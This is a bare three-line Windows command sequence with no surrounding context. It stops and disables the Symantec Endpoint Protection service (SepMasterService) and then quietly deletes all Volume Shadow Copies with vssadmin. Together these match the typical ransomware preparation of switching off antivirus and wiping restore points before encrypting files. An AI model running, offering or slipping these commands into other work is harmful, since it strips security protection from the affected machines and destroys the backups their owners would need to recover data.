sc stop SepMasterService
sc config SepMasterService start= disabled
cmd /C vssadmin.exe Delete Shadows /All /Quiet
